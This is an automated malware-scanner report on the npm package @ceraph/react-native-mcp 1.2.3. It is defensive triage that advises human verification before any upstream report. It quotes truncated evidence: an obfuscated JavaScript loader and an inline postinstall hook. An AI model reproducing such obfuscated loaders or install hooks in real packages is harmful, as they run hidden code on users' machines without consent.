# Suspicious package report: `@ceraph/react-native-mcp` 1.2.3 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `@ceraph/react-native-mcp` |
| Version | `1.2.3` |
| Ecosystem | npm |
| Risk score | 85 / 100 (high) |
| Published | 2026-12-04T07:42:17Z |
| Scanned | 2026-12-05T22:52:05Z |
| Registry page | https://www.npmjs.com/package/@ceraph/react-native-mcp/v/1.2.3 |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 4 files)

  Evidence in `package/dist/cli.js`:

  ```text
  const _0x1cdcba=_0x5d9f;(function(_0x4ba7bb,_0xd8952d){const _0xd81e0=_0x5d9f,_0x16b154=_0x4ba7bb();while(!![]){try{const _0x55801d=-parseInt(_0xd81e0(0xa9f))/0x1*(parseInt(_0xd81e0(0x3cd))/0x2)+pars…
  ```

- **npm-install-hook** (high, +40): 'postinstall' script runs a shell, downloader or inline code at install time.

  Evidence in `package.json`:

  ```text
  "postinstall": "node -e "try{var e=process.env;if(e.CI||e.CERAPH_SKIP_POSTINSTALL||require('fs').existsSync(process.cwd()+'/../../pnpm-workspace.yaml'))process.exit(0);process.stderr.write('\n[@cerap…
  ```


## Suggested text for an upstream report

The npm package `@ceraph/react-native-mcp` version `1.2.3` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 4 files)
- 'postinstall' script runs a shell, downloader or inline code at install time.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2F%40ceraph%2Freact-native-mcp%401.2.3&package=npm%2F%40ceraph%2Freact-native-mcp%401.2.3
